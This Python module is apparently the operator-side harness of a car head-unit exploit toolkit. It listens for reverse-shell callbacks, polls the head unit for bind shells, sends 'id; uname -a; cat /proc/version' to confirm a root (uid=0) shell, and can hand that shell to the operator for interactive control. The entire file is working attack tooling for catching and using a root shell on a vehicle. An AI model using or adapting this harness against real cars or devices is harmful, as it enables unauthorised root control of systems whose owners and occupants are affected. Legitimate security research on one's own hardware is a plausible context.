"""Network monitor for field-testing a workqueue image against a car.

This tool only provides the laptop-side test harness. It does not create or
modify exploit images. Success is a connected shell with `uid=0`; a reboot or
the string "leyendo" is not success.
"""

from __future__ import annotations

import logging
import queue
import re
import select
import socket
import sys
import threading
import time
from dataclasses import dataclass
from typing import Iterable

from .versions import VersionSpec

LOGGER = logging.getLogger(__name__)

DIAGNOSTIC_COMMAND = "id; uname -a; cat /proc/version; echo __TONY_REPRO_DONE__"
DIAGNOSTIC_MARKER = "__TONY_REPRO_DONE__"
UID0_RE = re.compile(r"uid=0\(root\)")


@dataclass(frozen=True)
class SessionResult:
    version: str
    mode: str
    port: int
    peer: str
    transcript: str
    uid0: bool
    marker_seen: bool
    elapsed_s: float


@dataclass(frozen=True)
class _Probe:
    transcript: str
    marker_seen: bool
    uid0: bool


def _recv_until(
    sock: socket.socket, marker: bytes, timeout: float
) -> str:
    sock.setblocking(False)
    data = bytearray()
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        remaining = max(0.0, deadline - time.monotonic())
        readable, _, _ = select.select([sock], [], [], min(0.2, remaining))
        if not readable:
            continue
        try:
            chunk = sock.recv(4096)
        except BlockingIOError:
            continue
        except OSError:
            break
        if not chunk:
            break
        data.extend(chunk)
        if marker in data:
            break
    return bytes(data).decode("utf-8", "replace")


def _probe_shell(
    sock: socket.socket,
    timeout: float,
    command: str = DIAGNOSTIC_COMMAND,
    marker: str = DIAGNOSTIC_MARKER,
) -> _Probe:
    """Send one diagnostic line and capture output until the sentinel."""
    transcript = ""
    try:
        sock.sendall((command + "\n").encode("utf-8"))
        transcript = _recv_until(sock, marker.encode("utf-8"), timeout)
    except OSError as exc:
        transcript = f"<socket error: {exc}>\n" + transcript
    return _Probe(
        transcript=transcript,
        marker_seen=marker in transcript,
        uid0=bool(UID0_RE.search(transcript)),
    )


def _interactive_loop(sock: socket.socket) -> None:
    """Bridge stdin/stdout to a connected shell. Best effort on POSIX."""
    stop = threading.Event()

    def reader() -> None:
        while not stop.is_set():
            readable, _, _ = select.select([sock], [], [], 0.25)
            if not readable:
                continue
            try:
                chunk = sock.recv(4096)
            except OSError:
                break
            if not chunk:
                break
            sys.stdout.write(chunk.decode("utf-8", "replace"))
            sys.stdout.flush()
        stop.set()

    thread = threading.Thread(target=reader, name="tony-shell-reader", daemon=True)
    thread.start()
    try:
        print(
            "[interactive] type commands; Ctrl-D or 'exit' ends the bridge",
            file=sys.stderr,
        )
        for line in sys.stdin:
            if stop.is_set():
                break
            sock.sendall(line.encode("utf-8"))
    except (EOFError, OSError, KeyboardInterrupt):
        pass
    finally:
        stop.set()
        thread.join(timeout=1.0)


def listen_reverse(
    ports: Iterable[int],
    bind_host: str,
    timeout: float,
    *,
    version: str = "",
    interactive: bool = False,
    stop_event: threading.Event | None = None,
) -> SessionResult | None:
    """Listen for a root-helper reverse connection on the given ports."""
    ports = tuple(ports)
    if not ports:
        return None
    listeners: dict[socket.socket, int] = {}
    errors: list[str] = []
    started = time.monotonic()
    deadline = started + timeout
    stop = stop_event or threading.Event()
    try:
        for port in ports:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.bind((bind_host, port))
                sock.listen(8)
                sock.setblocking(False)
                listeners[sock] = port
            except OSError as exc:
                errors.append(f"{bind_host}:{port}: {exc}")
                sock.close()
        if not listeners:
            raise RuntimeError("could not bind reverse listener(s): " + "; ".join(errors))
        LOGGER.info("listening reverse on %s", ", ".join(str(p) for p in listeners.values()))
        while not stop.is_set() and time.monotonic() < deadline:
            readable, _, _ = select.select(list(listeners), [], [], 0.25)
            for listener in readable:
                try:
                    conn, address = listener.accept()
                except OSError:
                    continue
                port = listeners[listener]
                elapsed = time.monotonic() - started
                LOGGER.info("reverse connection from %s:%s on port %s", address[0], address[1], port)
                try:
                    conn.settimeout(2.0)
                    probe = _probe_shell(conn, min(10.0, max(2.0, timeout - elapsed)))
                    peer = f"{address[0]}:{address[1]}"
                    result = SessionResult(
                        version=version,
                        mode="reverse",
                        port=port,
                        peer=peer,
                        transcript=probe.transcript,
                        uid0=probe.uid0,
                        marker_seen=probe.marker_seen,
                        elapsed_s=elapsed,
                    )
                    if interactive:
                        conn.setblocking(True)
                        _interactive_loop(conn)
                    return result
                finally:
                    conn.close()
        return None
    finally:
        for sock in listeners:
            sock.close()


def poll_forward(
    target: str,
    ports: Iterable[int],
    timeout: float,
    *,
    interval: float = 2.0,
    version: str = "",
    interactive: bool = False,
    stop_event: threading.Event | None = None,
) -> SessionResult | None:
    """Poll HU listener ports and probe the first accepting service."""
    ports = tuple(ports)
    if not ports:
        return None
    started = time.monotonic()
    deadline = started + timeout
    stop = stop_event or threading.Event()
    last_errors: dict[int, str] = {}
    while not stop.is_set() and time.monotonic() < deadline:
        remaining = max(0.0, deadline - time.monotonic())
        for port in ports:
            if stop.is_set() or time.monotonic() >= deadline:
                break
            try:
                conn = socket.create_connection(
                    (target, port), timeout=min(2.0, max(0.2, remaining))
                )
            except OSError as exc:
                last_errors[port] = str(exc)
                continue
            elapsed = time.monotonic() - started
            LOGGER.info("forward connection to %s:%s", target, port)
            try:
                conn.settimeout(2.0)
                probe = _probe_shell(conn, min(10.0, max(2.0, timeout - elapsed)))
                result = SessionResult(
                    version=version,
                    mode="forward",
                    port=port,
                    peer=f"{target}:{port}",
                    transcript=probe.transcript,
                    uid0=probe.uid0,
                    marker_seen=probe.marker_seen,
                    elapsed_s=elapsed,
                )
                if interactive:
                    conn.setblocking(True)
                    _interactive_loop(conn)
                return result
            finally:
                conn.close()
        if stop.is_set():
            break
        stop.wait(min(interval, max(0.0, deadline - time.monotonic())))
    if last_errors:
        LOGGER.debug("last forward errors: %s", last_errors)
    return None


def run_session(
    spec: VersionSpec,
    *,
    target: str | None,
    bind_host: str = "0.0.0.0",
    timeout: float = 600.0,
    forward_ports: tuple[int, ...] | None = None,
    reverse_ports: tuple[int, ...] | None = None,
    interactive: bool = False,
) -> SessionResult | None:
    """Run forward and reverse probes for one version concurrently."""
    f_ports = spec.listener_ports if forward_ports is None else forward_ports
    r_ports = spec.reverse_ports if reverse_ports is None else reverse_ports
    if f_ports and not target:
        LOGGER.warning("forward ports %s skipped: no --target supplied", f_ports)
        f_ports = ()
    if not f_ports and not r_ports:
        raise ValueError("no probe ports selected")
    results: queue.Queue[tuple[str, SessionResult | None, BaseException | None]] = queue.Queue()
    stop = threading.Event()

    def reverse_worker() -> None:
        try:
            result = listen_reverse(
                r_ports,
                bind_host,
                timeout,
                version=spec.version,
                interactive=interactive,
                stop_event=stop,
            )
            results.put(("reverse", result, None))
        except BaseException as exc:  # worker boundary
            results.put(("reverse", None, exc))

    def forward_worker() -> None:
        try:
            assert target is not None
            result = poll_forward(
                target,
                f_ports,
                timeout,
                version=spec.version,
                interactive=interactive,
                stop_event=stop,
            )
            results.put(("forward", result, None))
        except BaseException as exc:  # worker boundary
            results.put(("forward", None, exc))

    threads: list[threading.Thread] = []
    if r_ports:
        threads.append(
            threading.Thread(
                target=reverse_worker, name="tony-reverse-worker", daemon=True
            )
        )
    if f_ports and target:
        threads.append(
            threading.Thread(
                target=forward_worker, name="tony-forward-worker", daemon=True
            )
        )
    for thread in threads:
        thread.start()
    deadline = time.monotonic() + timeout + 5.0
    winner: SessionResult | None = None
    errors: list[BaseException] = []
    remaining_workers = len(threads)
    while remaining_workers > 0 and time.monotonic() < deadline:
        try:
            _mode, result, error = results.get(timeout=0.5)
        except queue.Empty:
            if all(not thread.is_alive() for thread in threads):
                break
            continue
        remaining_workers -= 1
        if error is not None:
            errors.append(error)
        if result is not None and winner is None:
            winner = result
            stop.set()
            break
    stop.set()
    for thread in threads:
        thread.join(timeout=3.0)
    if winner is not None:
        return winner
    if errors:
        raise errors[0]
    return None
